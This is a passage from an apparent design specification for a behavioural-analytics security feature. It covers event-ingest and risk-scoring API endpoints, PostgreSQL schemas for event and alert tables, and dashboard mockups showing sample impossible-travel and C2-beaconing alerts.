  "entity_type": "user",
  "timestamp": "2026-05-22T09:15:00Z",
  "operation": "s3:GetObject",
  "resource": "s3://hr-data/payroll/2026-Q2.csv",
  "resource_type": "object",
  "service": "s3",
  "bytes": 2048000000,
  "sensitive": true,
  "sensitivity_tags": ["pii", "payroll"],
  "api_name": "GetObject",
  "user_agent": "aws-sdk-python/1.28",
  "source_ip": "10.0.1.20",
  "source_geo": {
    "city": "New York",
    "country": "US"
  },
  "process_id": "proc-022",
  "hostname": "corp-laptop-42"
}
```

| Field | Type | Required | Description |
|---|---|---|---|
| `event_id` | string | Y | Unique event identifier. |
| `entity_id` | string | Y | User or host ID. |
| `entity_type` | string | Y | `user` or `host`. |
| `timestamp` | string (ISO8601) | Y | Event timestamp. |
| `operation` | string | Y | `s3:GetObject`, `s3:PutObject`, `s3:DeleteObject`, `db:SELECT`, `db:INSERT`, `db:UPDATE`, `db:DELETE`, `file:read`, `file:write`, `file:delete`, `api:call`. |
| `resource` | string | Y | Fully-qualified resource identifier (S3 URI, DB table, file path, API endpoint). |
| `resource_type` | string | N | `object`, `table`, `file`, `api`. |
| `service` | string | N | `s3`, `rds`, `dynamodb`, `filesystem`, `lambda`, `api_gateway`. |
| `bytes` | integer | N | Number of bytes accessed (0 if unknown). |
| `sensitive` | boolean | N | Whether the data is tagged as sensitive. |
| `sensitivity_tags` | array[string] | N | List of sensitivity classifications. |
| `api_name` | string | N | API method name for API calls. |
| `user_agent` | string | N | Client used. |
| `source_ip` | string | N | Originating IP address. |
| `source_geo` | object | N | Geo-location for the source IP. |
| `process_id` | string | N | Correlating process event ID. |
| `hostname` | string | N | Hostname of the originating device. |

**Response `202 Accepted`:**
```json
{
  "status": "accepted",
  "event_id": "data-089",
  "queued": true
}
```

### 5.4 `POST /api/ueba/ingest/process`

Ingest a process execution event.

**Request:**
```json
{
  "event_id": "proc-031",
  "entity_id": "srv-db-01",
  "entity_type": "host",
  "timestamp": "2026-05-22T10:00:00Z",
  "pid": 1234,
  "ppid": 1,
  "binary_path": "/usr/bin/bash",
  "binary_hash": "sha256:a1b2c3...",
  "cmdline": "bash -c 'echo test'",
  "uid": 1001,
  "username": "jdoe",
  "parent_binary": "/usr/sbin/sshd",
  "grandparent_binary": "systemd",
  "dlls_loaded": ["libc.so.6", "libncurses.so.5"],
  "signature_status": "unsigned",
  "script_interpreter": false,
  "exit_code": 0,
  "tree_depth": 4,
  "children_count": 2
}
```

| Field | Type | Required | Description |
|---|---|---|---|
| `event_id` | string | Y | Unique event identifier. |
| `entity_id` | string | Y | Host ID. |
| `entity_type` | string | Y | `host`. |
| `timestamp` | string (ISO8601) | Y | Event timestamp. |
| `pid` | integer | Y | Process ID. |
| `ppid` | integer | Y | Parent process ID. |
| `binary_path` | string | Y | Full path to the executable. |
| `binary_hash` | string | N | SHA-256 hash of the binary. |
| `cmdline` | string | N | Full command line (may be truncated at 4096 chars). |
| `uid` | integer | N | User ID of the process owner. |
| `username` | string | N | Username of the process owner. |
| `parent_binary` | string | N | Binary path of the parent process. |
| `grandparent_binary` | string | N | Binary path of the grandparent process. |
| `dlls_loaded` | array[string] | N | List of shared libraries / DLLs loaded at start. |
| `signature_status` | string | N | `signed`, `unsigned`, `invalid_signature`, `unknown`. |
| `script_interpreter` | boolean | N | Whether the binary is a script interpreter (python, bash, powershell, etc.). |
| `exit_code` | integer | N | Process exit code (null if still running). |
| `tree_depth` | integer | N | Depth in the process tree (root init = 1). |
| `children_count` | integer | N | Number of child processes spawned so far. |

**Response `202 Accepted`:**
```json
{
  "status": "accepted",
  "event_id": "proc-031",
  "queued": true
}
```

### 5.5 `GET /api/ueba/users/{id}/score`

Get the current holistic risk score and per-axis breakdown for a user or host entity.

**Path Parameters:**

| Param | Type | Description |
|---|---|---|
| `id` | string | Entity ID (e.g. `usr_jdoe` or `srv-db-01`). |

**Query Parameters:**

| Param | Type | Default | Description |
|---|---|---|---|
| `entity_type` | string | `user` | `user` or `host`. |

**Response `200 OK`:**
```json
{
  "status": "success",
  "data": {
    "entity_id": "usr_jdoe",
    "entity_type": "user",
    "entity_risk_score": 0.87,
    "entity_risk_level": "high",
    "axis_breakdown": {
      "auth": {
        "risk_score": 0.92,
        "risk_level": "critical",
        "top_anomalies": [
          {"feature": "geo_velocity_kmh", "value": 1423.0, "z_score": 6.2, "contribution": 0.41},
          {"feature": "fail_rate",        "value": 12.0,   "z_score": 4.1, "contribution": 0.27},
          {"feature": "off_hours_ratio",  "value": 0.85,   "z_score": 3.3, "contribution": 0.18}
        ],
        "model_scores": {
          "z_score": 0.88,
          "isolation_forest": 0.91,
          "lof": 0.79,
          "ensemble": 0.92
        },
        "last_updated": "2026-05-22T08:05:01Z"
      },
      "network": {
        "risk_score": 0.45,
        "risk_level": "low",
        "top_anomalies": [
          {"feature": "unique_dst_ips", "value": 28, "z_score": 2.1, "contribution": 0.12}
        ],
        "model_scores": {
          "z_score": 0.35,
          "isolation_forest": 0.42,
          "lof": 0.31,
          "ensemble": 0.45
        },
        "last_updated": "2026-05-22T08:00:00Z"
      },
      "data": {
        "risk_score": 0.12,
        "risk_level": "low",
        "top_anomalies": [],
        "model_scores": {
          "z_score": 0.10,
          "isolation_forest": 0.15,
          "lof": 0.08,
          "ensemble": 0.12
        },
        "last_updated": "2026-05-22T07:00:00Z"
      },
      "process": {
        "risk_score": 0.01,
        "risk_level": "low",
        "top_anomalies": [],
        "model_scores": {
          "z_score": 0.01,
          "isolation_forest": 0.02,
          "lof": 0.01,
          "ensemble": 0.01
        },
        "last_updated": "2026-05-22T07:00:00Z"
      }
    },
    "feature_count": 38,
    "window_duration_hours": 1,
    "cold_start": false,
    "days_since_first_seen": 187,
    "total_events_scored": 45230,
    "model_version": "2026-05-22-07-00-00",
    "last_scored": "2026-05-22T08:05:01Z"
  }
}
```

**Risk level mapping:**

| Score Range | Level |
|---|---|
| 0.00 – 0.30 | Low |
| 0.31 – 0.55 | Medium |
| 0.56 – 0.79 | High |
| 0.80 – 1.00 | Critical |

### 5.6 `GET /api/ueba/users/{id}/timeline`

Get the time-series of risk scores for a given entity.

**Path Parameters:**

| Param | Type | Description |
|---|---|---|
| `id` | string | Entity ID. |

**Query Parameters:**

| Param | Type | Default | Description |
|---|---|---|---|
| `entity_type` | string | `user` | `user` or `host`. |
| `window` | string | `24h` | How far back. Valid: `1h`, `6h`, `24h`, `7d`, `30d`. |
| `bucket` | string | `1h` | Aggregation bucket size: `5m`, `15m`, `1h`, `6h`, `1d`. |

**Response `200 OK`:**
```json
{
  "status": "success",
  "data": {
    "entity_id": "usr_jdoe",
    "entity_type": "user",
    "window": "24h",
    "bucket": "1h",
    "buckets": [
      {
        "bucket_start": "2026-05-21T08:00:00Z",
        "bucket_end": "2026-05-21T09:00:00Z",
        "entity_risk_score": 0.12,
        "axis_risks": {"auth": 0.10, "net": 0.08, "data": 0.05, "proc": 0.02},
        "event_count": 45,
        "anomaly_count": 0
      },
      {
        "bucket_start": "2026-05-21T09:00:00Z",
        "bucket_end": "2026-05-21T10:00:00Z",
        "entity_risk_score": 0.15,
        "axis_risks": {"auth": 0.12, "net": 0.09, "data": 0.06, "proc": 0.03},
        "event_count": 52,
        "anomaly_count": 0
      },
      {
        "bucket_start": "2026-05-22T07:00:00Z",
        "bucket_end": "2026-05-22T08:00:00Z",
        "entity_risk_score": 0.45,
        "axis_risks": {"auth": 0.40, "net": 0.22, "data": 0.10, "proc": 0.05},
        "event_count": 68,
        "anomaly_count": 0
      },
      {
        "bucket_start": "2026-05-22T08:00:00Z",
        "bucket_end": "2026-05-22T09:00:00Z",
        "entity_risk_score": 0.92,
        "axis_risks": {"auth": 0.92, "net": 0.45, "data": 0.12, "proc": 0.01},
        "event_count": 78,
        "anomaly_count": 1,
        "anomalies": [
          {
            "alert_id": "ueba-01J2...",
            "rule": "impossible_travel",
            "severity": 8.7,
            "severity_label": "high",
            "timestamp": "2026-05-22T08:05:01Z"
          }
        ]
      }
    ],
    "trend_direction": "increasing",
    "percentile_rank_current": 97.2,
    "percentile_rank_24h_ago": 35.1
  }
}
```

### 5.7 `GET /api/ueba/alerts`

List and filter UEBA-generated alerts.

**Query Parameters:**

| Param | Type | Default | Description |
|---|---|---|---|
| `entity_id` | string | — | Filter by entity. |
| `entity_type` | string | — | `user`, `host`, or omit for both. |
| `rule` | string | — | Filter by rule name. |
| `severity_min` | float | 0.0 | Minimum severity (0–10). |
| `severity_max` | float | 10.0 | Maximum severity. |
| `status` | string | — | `open`, `acknowledged`, `resolved`, `dismissed`. |
| `limit` | int | 50 | Max results (1–200). |
| `offset` | int | 0 | Pagination offset. |
| `sort_by` | string | `timestamp` | `timestamp`, `severity`, `entity_risk_score`. |
| `sort_order` | string | `desc` | `asc` or `desc`. |
| `since` | string (ISO8601) | — | Lower timestamp bound. |
| `until` | string (ISO8601) | — | Upper timestamp bound. |

**Response `200 OK`:**
```json
{
  "status": "success",
  "data": {
    "alerts": [
      {
        "alert_id": "ueba-01J2AB3XK9MN...",
        "rule": "impossible_travel",
        "entity_id": "usr_jdoe",
        "entity_type": "user",
        "severity": 8.7,
        "severity_label": "high",
        "entity_risk_score": 0.92,
        "axis": "auth",
        "title": "Impossible Travel — usr_jdoe: New York → Moscow in 5 minutes",
        "description": "User usr_jdoe logged in from New York, US at 08:00:00Z and Moscow, RU at 08:05:00Z (1423 km/h).",
        "status": "open",
        "acknowledged_by": null,
        "acknowledged_at": null,
        "events_count": 2,
        "timestamp": "2026-05-22T08:05:01Z",
        "created_at": "2026-05-22T08:05:02Z"
      },
      {
        "alert_id": "ueba-01J2CD4Y5L...",
        "rule": "c2_beaconing",
        "entity_id": "srv-web-01",
        "entity_type": "host",
        "severity": 9.5,
        "severity_label": "critical",
        "entity_risk_score": 0.97,
        "axis": "net",
        "title": "C2 Beaconing — srv-web-01: 60s periodic connections to 2 external IPs",
        "description": "Host srv-web-01 shows strong FFT periodicity (0.94) with only 2 unique destinations — consistent with C2 beaconing.",
        "status": "open",
        "acknowledged_by": null,
        "acknowledged_at": null,
        "events_count": 4,
        "timestamp": "2026-05-22T11:03:01Z",
        "created_at": "2026-05-22T11:03:02Z"
      }
    ],
    "pagination": {
      "total": 2,
      "limit": 50,
      "offset": 0,
      "returned": 2
    },
    "summary": {
      "total_open": 2,
      "total_acknowledged": 0,
      "total_resolved": 0,
      "avg_severity": 9.1,
      "max_severity": 9.5,
      "by_rule": {
        "impossible_travel": 1,
        "c2_beaconing": 1
      },
      "by_axis": {
        "auth": 1,
        "net": 1
      }
    }
  }
}
```

### 5.8 `PATCH /api/ueba/alerts/{alert_id}`

Acknowledge, resolve, or dismiss an alert.

**Request:**
```json
{
  "status": "acknowledged",
  "acknowledged_by": "analyst_01",
  "comment": "Investigating impossible travel — user reported VPN usage."
}
```

| Field | Type | Required | Description |
|---|---|---|---|
| `status` | string | Y | `acknowledged`, `resolved`, `dismissed`. |
| `acknowledged_by` | string | N | Analyst user ID. |
| `comment` | string | N | Analyst comment. |

**Response `200 OK`:**
```json
{
  "status": "success",
  "data": {
    "alert_id": "ueba-01J2AB3XK9MN...",
    "previous_status": "open",
    "current_status": "acknowledged",
    "updated_at": "2026-05-22T12:00:00Z"
  }
}
```

---

## 6. Database Schema

Six PostgreSQL tables store all UEBA state.

### 6.1 `auth_events`

```sql
CREATE TABLE auth_events (
    id                BIGSERIAL       PRIMARY KEY,
    event_id          VARCHAR(128)    NOT NULL,
    entity_id         VARCHAR(128)    NOT NULL,
    entity_type       VARCHAR(16)     NOT NULL DEFAULT 'user',
    timestamp         TIMESTAMPTZ     NOT NULL,
    event_type        VARCHAR(32)     NOT NULL,
    success           BOOLEAN         NOT NULL,
    source_ip         INET            NOT NULL,
    source_geo_city   VARCHAR(128),
    source_geo_country VARCHAR(64),
    source_geo_lat    DOUBLE PRECISION,
    source_geo_lon    DOUBLE PRECISION,
    auth_method       VARCHAR(32),
    user_agent        TEXT,
    target_resource   VARCHAR(256),
    hostname          VARCHAR(256),
    service_account   BOOLEAN         NOT NULL DEFAULT false,
    session_id        VARCHAR(128),
    tenant_id         VARCHAR(64)     NOT NULL DEFAULT 'default',
    raw_payload       JSONB,
    ingested_at       TIMESTAMPTZ     NOT NULL DEFAULT NOW(),

    CONSTRAINT uq_auth_events_event_id UNIQUE (event_id)
);

CREATE INDEX idx_auth_events_entity_time ON auth_events (entity_id, timestamp DESC);
CREATE INDEX idx_auth_events_tenant_time ON auth_events (tenant_id, timestamp DESC);
CREATE INDEX idx_auth_events_source_ip   ON auth_events (source_ip);
CREATE INDEX idx_auth_events_type_time   ON auth_events (event_type, timestamp DESC);
```

### 6.2 `net_events`

```sql
CREATE TABLE net_events (
    id                BIGSERIAL       PRIMARY KEY,
    event_id          VARCHAR(128)    NOT NULL,
    entity_id         VARCHAR(128)    NOT NULL,
    entity_type       VARCHAR(16)     NOT NULL DEFAULT 'host',
    timestamp         TIMESTAMPTZ     NOT NULL,
    src_ip            INET            NOT NULL,
    dst_ip            INET            NOT NULL,
    dst_port          INTEGER         NOT NULL,
    protocol          VARCHAR(8)      NOT NULL,
    bytes_sent        BIGINT          NOT NULL DEFAULT 0,
    bytes_received    BIGINT          NOT NULL DEFAULT 0,
    duration_ms       INTEGER,
    tls_version       VARCHAR(16),
    tls_sni           VARCHAR(256),
    tls_success       BOOLEAN,
    dns_query         VARCHAR(512),
    process_id        VARCHAR(128),
    user_id           VARCHAR(128),
    tenant_id         VARCHAR(64)     NOT NULL DEFAULT 'default',
    raw_payload       JSONB,
    ingested_at       TIMESTAMPTZ     NOT NULL DEFAULT NOW(),

    CONSTRAINT uq_net_events_event_id UNIQUE (event_id)
);

CREATE INDEX idx_net_events_entity_time  ON net_events (entity_id, timestamp DESC);
CREATE INDEX idx_net_events_tenant_time  ON net_events (tenant_id, timestamp DESC);
CREATE INDEX idx_net_events_dst_ip       ON net_events (dst_ip);
CREATE INDEX idx_net_events_src_ip       ON net_events (src_ip);
CREATE INDEX idx_net_events_dst_port     ON net_events (dst_port);
```

### 6.3 `data_events`

```sql
CREATE TABLE data_events (
    id                BIGSERIAL       PRIMARY KEY,
    event_id          VARCHAR(128)    NOT NULL,
    entity_id         VARCHAR(128)    NOT NULL,
    entity_type       VARCHAR(16)     NOT NULL DEFAULT 'user',
    timestamp         TIMESTAMPTZ     NOT NULL,
    operation         VARCHAR(64)     NOT NULL,
    resource          TEXT            NOT NULL,
    resource_type     VARCHAR(32),
    service           VARCHAR(64),
    bytes             BIGINT          NOT NULL DEFAULT 0,
    sensitive         BOOLEAN         NOT NULL DEFAULT false,
    sensitivity_tags  TEXT[],
    api_name          VARCHAR(128),
    user_agent        TEXT,
    source_ip         INET,
    source_geo_city   VARCHAR(128),
    source_geo_country VARCHAR(64),
    process_id        VARCHAR(128),
    hostname          VARCHAR(256),
    tenant_id         VARCHAR(64)     NOT NULL DEFAULT 'default',
    raw_payload       JSONB,
    ingested_at       TIMESTAMPTZ     NOT NULL DEFAULT NOW(),

    CONSTRAINT uq_data_events_event_id UNIQUE (event_id)
);

CREATE INDEX idx_data_events_entity_time ON data_events (entity_id, timestamp DESC);
CREATE INDEX idx_data_events_tenant_time ON data_events (tenant_id, timestamp DESC);
CREATE INDEX idx_data_events_operation   ON data_events (operation);
CREATE INDEX idx_data_events_resource    ON data_events (resource);
CREATE INDEX idx_data_events_sensitive   ON data_events (sensitive) WHERE sensitive = true;
```

### 6.4 `proc_events`

```sql
CREATE TABLE proc_events (
    id                  BIGSERIAL       PRIMARY KEY,
    event_id            VARCHAR(128)    NOT NULL,
    entity_id           VARCHAR(128)    NOT NULL,
    entity_type         VARCHAR(16)     NOT NULL DEFAULT 'host',
    timestamp           TIMESTAMPTZ     NOT NULL,
    pid                 INTEGER         NOT NULL,
    ppid                INTEGER         NOT NULL,
    binary_path         TEXT            NOT NULL,
    binary_hash         VARCHAR(64),
    cmdline             TEXT,
    uid                 INTEGER,
    username            VARCHAR(128),
    parent_binary       TEXT,
    grandparent_binary  TEXT,
    dlls_loaded         TEXT[],
    signature_status    VARCHAR(32),
    script_interpreter  BOOLEAN         NOT NULL DEFAULT false,
    exit_code           INTEGER,
    tree_depth          INTEGER         NOT NULL DEFAULT 1,
    children_count      INTEGER         NOT NULL DEFAULT 0,
    session_id          VARCHAR(128),
    tenant_id           VARCHAR(64)     NOT NULL DEFAULT 'default',
    raw_payload         JSONB,
    ingested_at         TIMESTAMPTZ     NOT NULL DEFAULT NOW(),

    CONSTRAINT uq_proc_events_event_id UNIQUE (event_id)
);

CREATE INDEX idx_proc_events_entity_time   ON proc_events (entity_id, timestamp DESC);
CREATE INDEX idx_proc_events_tenant_time   ON proc_events (tenant_id, timestamp DESC);
CREATE INDEX idx_proc_events_binary_path   ON proc_events (binary_path);
CREATE INDEX idx_proc_events_parent_child  ON proc_events (entity_id, ppid, pid);
CREATE INDEX idx_proc_events_script_interp ON proc_events (script_interpreter) WHERE script_interpreter = true;
```

### 6.5 `user_scores`

```sql
CREATE TABLE user_scores (
    id                  BIGSERIAL       PRIMARY KEY,
    entity_id           VARCHAR(128)    NOT NULL,
    entity_type         VARCHAR(16)     NOT NULL,
    tenant_id           VARCHAR(64)     NOT NULL DEFAULT 'default',

    -- Holistic score
    entity_risk_score   DOUBLE PRECISION NOT NULL DEFAULT 0.0,
    entity_risk_level   VARCHAR(16)     NOT NULL DEFAULT 'low',

    -- Per-axis scores
    auth_axis_risk      DOUBLE PRECISION NOT NULL DEFAULT 0.0,
    network_axis_risk   DOUBLE PRECISION NOT NULL DEFAULT 0.0,
    data_axis_risk      DOUBLE PRECISION NOT NULL DEFAULT 0.0,
    proc_axis_risk      DOUBLE PRECISION NOT NULL DEFAULT 0.0,

    -- Model version
    model_version       VARCHAR(64),

    -- Cold-start tracking
    cold_start          BOOLEAN         NOT NULL DEFAULT true,
    first_seen_at       TIMESTAMPTZ     NOT NULL DEFAULT NOW(),
    total_events_scored BIGINT          NOT NULL DEFAULT 0,

    -- Metadata
    last_scored_at      TIMESTAMPTZ     NOT NULL DEFAULT NOW(),
    updated_at          TIMESTAMPTZ     NOT NULL DEFAULT NOW(),

    CONSTRAINT uq_user_scores_entity UNIQUE (entity_id, entity_type, tenant_id)
);

CREATE INDEX idx_user_scores_risk        ON user_scores (entity_risk_score DESC);
CREATE INDEX idx_user_scores_entity_type ON user_scores (entity_type, entity_risk_score DESC);
CREATE INDEX idx_user_scores_tenant      ON user_scores (tenant_id, entity_risk_score DESC);
CREATE INDEX idx_user_scores_last_scored ON user_scores (last_scored_at DESC);
```

### 6.6 `ueba_alerts`

```sql
CREATE TABLE ueba_alerts (
    id                  BIGSERIAL       PRIMARY KEY,
    alert_id            VARCHAR(128)    NOT NULL,
    rule                VARCHAR(64)     NOT NULL,
    title               TEXT            NOT NULL,
    description         TEXT            NOT NULL,
    severity            DOUBLE PRECISION NOT NULL,
    severity_label      VARCHAR(16)     NOT NULL,
    entity_id           VARCHAR(128)    NOT NULL,
    entity_type         VARCHAR(16)     NOT NULL,
    entity_risk_score   DOUBLE PRECISION NOT NULL,
    axis                VARCHAR(16)     NOT NULL,
    contributing_features JSONB         NOT NULL,
    evidence            JSONB           NOT NULL,
    events_count        INTEGER         NOT NULL DEFAULT 0,
    status              VARCHAR(24)     NOT NULL DEFAULT 'open',
        -- ENUM: 'open', 'acknowledged', 'resolved', 'dismissed'
    acknowledged_by     VARCHAR(128),
    acknowledged_at     TIMESTAMPTZ,
    resolved_at         TIMESTAMPTZ,
    resolved_by         VARCHAR(128),
    dismissal_reason    TEXT,
    tenant_id           VARCHAR(64)     NOT NULL DEFAULT 'default',
    timestamp           TIMESTAMPTZ     NOT NULL,
    created_at          TIMESTAMPTZ     NOT NULL DEFAULT NOW(),
    updated_at          TIMESTAMPTZ     NOT NULL DEFAULT NOW(),

    CONSTRAINT uq_ueba_alerts_alert_id UNIQUE (alert_id)
);

CREATE INDEX idx_ueba_alerts_entity     ON ueba_alerts (entity_id, timestamp DESC);
CREATE INDEX idx_ueba_alerts_status     ON ueba_alerts (status, timestamp DESC);
CREATE INDEX idx_ueba_alerts_severity   ON ueba_alerts (severity DESC);
CREATE INDEX idx_ueba_alerts_rule       ON ueba_alerts (rule, timestamp DESC);
CREATE INDEX idx_ueba_alerts_tenant_time ON ueba_alerts (tenant_id, timestamp DESC);
CREATE INDEX idx_ueba_alerts_axis       ON ueba_alerts (axis, severity DESC);
CREATE INDEX idx_ueba_alerts_timestamp  ON ueba_alerts (timestamp DESC);
```

---

## 7. Frontend Design

### 7.1 Enhanced `/anomaly` Page

The existing `/anomaly` page is upgraded with UEBA-specific cards and the per-user detail panel.

```
┌──────────────────────────────────────────────────────────────────────────────────────────────┐
│  threatPulse  │  Incidents  │  Network Graph  │  Anomalies  │  UEBA  │  Settings    [user]  │
├──────────────────────────────────────────────────────────────────────────────────────────────┤
│                                                                                              │
│  Multi-Modal UEBA — Real-Time Behavioral Analytics     [Last Updated: 30s ago]   [Refresh]  │
│                                                                                              │
│  ┌──────────────┐  ┌──────────────┐  ┌──────────────┐  ┌──────────────┐  ┌──────────────┐  │
│  │  Entity Risk  │  │  Users at     │  │  Hosts at    │  │  Active      │  │  Avg Risk    │  │
│  │  Distribution │  │  Risk (>0.7) │  │  Risk (>0.7) │  │  Alerts     │  │  Score       │  │
│  │               │  │              │  │              │  │              │  │              │  │
│  │  ████████░░░  │  │    ██░░░░    │  │    █░░░░░    │  │     ████     │  │    0.34      │  │
│  │  23% critical │  │  12 users    │  │   5 hosts    │  │   18 open    │  │              │  │
│  │  18% high     │  │  +3 vs 24h   │  │  +2 vs 24h   │  │  +5 vs 24h   │  │  ▲ 0.12      │  │
│  │  31% medium   │  │  ▲ trending  │  │  ▲ trending  │  │  ▲ trending  │  │  from 24h ago│  │
│  │  28% low      │  │              │  │              │  │              │  │              │  │
│  └──────────────┘  └──────────────┘  └──────────────┘  └──────────────┘  └──────────────┘  │
│                                                                                              │
│  ┌─────────────────────────────────────────────────────────────────────────────────────────┐ │
│  │  Score Timeline — Entity Risk Over Time  (Last 24h)               [1h ▾]  [Show All ▾] │ │
│  │                                                                                         │ │
│  │  1.0 ┤                                                                                  │ │
│  │      │                          ╱╲                                                     │ │
│  │  0.8 ┤                         ╱  ╲       ╱╲                                           │ │
│  │      │                        ╱    ╲     ╱  ╲                                          │ │
│  │  0.6 ┤                       ╱      ╲   ╱    ╲  ╱╲                                     │ │
│  │      │                      ╱        ╲ ╱      ╲╱  ╲                                    │ │
│  │  0.4 ┤───────╲──╱──────────╱──────────╲────────────╲────────────────────               │ │
│  │      │  ╱╲    ╲╱                               ╱╲    ╲                                 │ │
│  │  0.2 ┤ ╱  ╲                                      ╲  ╲                                  │ │
│  │      │╱    ╲                                       ╲  ╲                                 │ │
│  │  0.0 ┼────────────────────────────────────────────────────────────────────              │ │
│  │      08:00  10:00  12:00  14:00  16:00  18:00  20:00  22:00  00:00  02:00  04:00  06:00 │
│  │                                                                                         │ │
│  │  Legend: ━━ Holistic Risk  ┈┈ Auth  ┈┈ Network  ┈┈ Data Access  ┈┈ Process             │ │
│  │  ● Hover to see score + contributing anomalies at that point                            │ │
│  └─────────────────────────────────────────────────────────────────────────────────────────┘ │
│                                                                                              │
│  ┌─────────────────────────────────────────────────────────────────────────────────────────┐ │
│  │  Filters:  [Entity Type ▾]  [Axis ▾]  [Risk Level ▾]  [Rule ▾]  [Status ▾]             │ │
│  │  Search:  [Entity ID or Name............................]  [Date Range ▾]  [Export ▾]  │ │
│  └─────────────────────────────────────────────────────────────────────────────────────────┘ │
│                                                                                              │
│  ┌─────────────────────────────────────────────────────────────────────────────────────────┐ │
│  │  User / Host Risk Table (sorted by entity_risk_score desc)              Page 1 of 8    │ │
│  │                                                                                         │ │
│  │  ┌───────┬───────────┬──────┬──────┬──────┬──────┬──────┬─────────┬──────────┬────────┐│ │
│  │  │ Risk  │ Entity    │ Type │ Auth │ Net  │ Data │ Proc │ Alerts  │ Last     │ Trend  ││ │
│  │  │ Level │           │      │ Risk │ Risk │ Risk │ Risk │ (open)  │ Scored   │        ││ │
│  │  ├───────┼───────────┼──────┼──────┼──────┼──────┼──────┼─────────┼──────────┼────────┤│ │
│  │  │ 🔴    │ usr_jdoe  │ user │ 0.92 │ 0.45 │ 0.12 │ 0.01 │  1      │ 08:05    │ ▲▲    ││ │
│  │  │ 0.92  │           │      │ crit │ low  │ low  │ low  │         │          │        ││ │
│  │  ├───────┼───────────┼──────┼──────┼──────┼──────┼──────┼─────────┼──────────┼────────┤│ │
│  │  │ 🔴    │srv-web-01 │ host │ 0.10 │ 0.94 │ 0.05 │ 0.22 │  1      │ 11:03    │ ▲▲▲   ││ │
│  │  │ 0.97  │           │      │ low  │ crit │ low  │ low  │         │          │        ││ │
│  │  ├───────┼───────────┼──────┼──────┼──────┼──────┼──────┼─────────┼──────────┼────────┤│ │
│  │  │ 🟡    │ usr_bsm   │ user │ 0.12 │ 0.08 │ 0.55 │ 0.02 │  0      │ 07:00    │ →     ││ │
│  │  │ 0.55  │           │      │ low  │ low  │ med  │ low  │         │          │        ││ │
│  │  ├───────┼───────────┼──────┼──────┼──────┼──────┼──────┼─────────┼──────────┼────────┤│ │
│  │  │ 🟡    │srv-db-01  │ host │ 0.05 │ 0.12 │ 0.10 │ 0.89 │  0      │ 10:00    │ ▲     ││ │
│  │  │ 0.60  │           │      │ low  │ low  │ low  │ crit │         │          │        ││ │
│  │  └───────┴───────────┴──────┴──────┴──────┴──────┴──────┴─────────┴──────────┴────────┘│ │
│  │                                                                                         │ │
│  │  [< Prev]  Page 1 of 8  [Next >]  [Rows per page: 25 ▾]                                │ │
│  └─────────────────────────────────────────────────────────────────────────────────────────┘ │
│                                                                                              │
└──────────────────────────────────────────────────────────────────────────────────────────────┘
```

### 7.2 Per-User Detail Panel (slide-out from right)

Triggered by clicking a row in the risk table.

```
┌─────────────────────────────────────────────────────────────────────────────────────────────┐
│  🔴 High Risk Entity  —  usr_jdoe                                         [× Close]         │
│                                                                                             │
│  ┌──────────────────────────────────────────────────────────────────────────────────────┐  │
│  │  Holistic Risk: 0.92  │  Auth: 0.92 crit  │  Net: 0.45 low  │  Data: 0.12 low       │  │
│  │   Process: 0.01 low   │  Cold Start: No    │  187 days of data  │  45k events scored │  │
│  │   Current Percentile: 97.2%                │  Trend: ▲▲ Rapidly Increasing           │  │
│  └──────────────────────────────────────────────────────────────────────────────────────┘  │
│                                                                                             │
│  ┌──────────────────────────────────────────────────────────────────────────────────────┐  │
│  │  Axis Breakdown (last scored: 2026-05-22T08:05:01Z)                                   │  │
│  │                                                                                       │  │
│  │  ┌──────────┬────────┬──────────┬──────────────────────────────────────────────────┐ │  │
│  │  │ Axis     │ Score  │ Level    │ Top Contributing Anomalies                       │ │  │
│  │  ├──────────┼────────┼──────────┼──────────────────────────────────────────────────┤ │  │
│  │  │ 🔴 Auth  │ 0.92   │ Critical │ • geo_velocity_kmh = 1423.0 (Z = +6.2)           │ │  │
│  │  │          │        │          │ • fail_rate = 12.0/hr (Z = +4.1)                 │ │  │
│  │  │          │        │          │ • off_hours_ratio = 0.85 (Z = +3.3)              │ │  │
│  │  │          │        │          │ Model scores: Z=0.88  IF=0.91  LOF=0.79          │ │  │
│  │  ├──────────┼────────┼──────────┼──────────────────────────────────────────────────┤ │  │
│  │  │ 🟢 Net   │ 0.45   │ Low      │ No significant anomalies found                   │ │  │
│  │  │          │        │          │ Model scores: Z=0.35  IF=0.42  LOF=0.31          │ │  │
│  │  ├──────────┼────────┼──────────┼──────────────────────────────────────────────────┤ │  │
│  │  │ 🟢 Data  │ 0.12   │ Low      │ No significant anomalies found                   │ │  │
│  │  ├──────────┼────────┼──────────┼──────────────────────────────────────────────────┤ │  │
│  │  │ 🟢 Proc  │ 0.01   │ Low      │ No significant anomalies found                   │ │  │
│  │  └──────────┴────────┴──────────┴──────────────────────────────────────────────────┘ │  │
│  └──────────────────────────────────────────────────────────────────────────────────────┘  │
│                                                                                             │
│  ┌──────────────────────────────────────────────────────────────────────────────────────┐  │
│  │  Event Timeline  (last 24 hours — filtered: auth)    [Auth ▾]  [Show raw events ▾]    │  │
│  │                                                                                       │  │
│  │  08:00:00 │ LOGIN  │ ✅ │ src=10.0.1.10        │ New York, US   │ password           │  │
│  │  08:01:00 │ LOGIN  │ ❌ │ src=10.0.1.10        │ New York, US   │ password           │  │
│  │  08:01:30 │ LOGIN  │ ❌ │ src=10.0.1.10        │ New York, US   │ password           │  │
│  │  08:02:00 │ MFA    │ ❌ │ src=10.0.1.10        │ New York, US   │ mfa_challenge      │  │
│  │  08:03:00 │ LOGIN  │ ❌ │ src=10.0.1.10        │ New York, US   │ password           │  │
│  │  08:04:00 │ LOGIN  │ ✅ │ src=10.0.1.10        │ New York, US   │ password           │  │
│  │  08:04:30 │ LOGIN  │ ❌ │ src=10.0.1.10        │ New York, US   │ password           │  │
│  │  08:05:00 │ LOGIN  │ ✅ │ src=203.0.113.5       │ Moscow, RU     │ password           │  │
│  │  ─────────────────────────────────────────────────────────────────────────────────── │  │
│  │  ⚠  Impossible Travel detected at 08:05:01Z — 1423 km/h between NY and Moscow        │  │
│  │                                                                                       │  │
│  │  [Show more events...]           [Download evidence bundle]      [Create incident]     │  │
│  └──────────────────────────────────────────────────────────────────────────────────────┘  │
│                                                                                             │
│  ┌──────────────────────────────────────────────────────────────────────────────────────┐  │
│  │  Active Alerts                                                                        │  │
│  │                                                                                       │  │
│  │  ┌──────────┬──────────────┬───────────┬───────────┬──────────────┬───────────────┐  │  │
│  │  │ Severity │ Rule         │ Timestamp │ Axis      │ Status       │ Actions       │  │  │
│  │  ├──────────┼──────────────┼───────────┼───────────┼──────────────┼───────────────┤  │  │
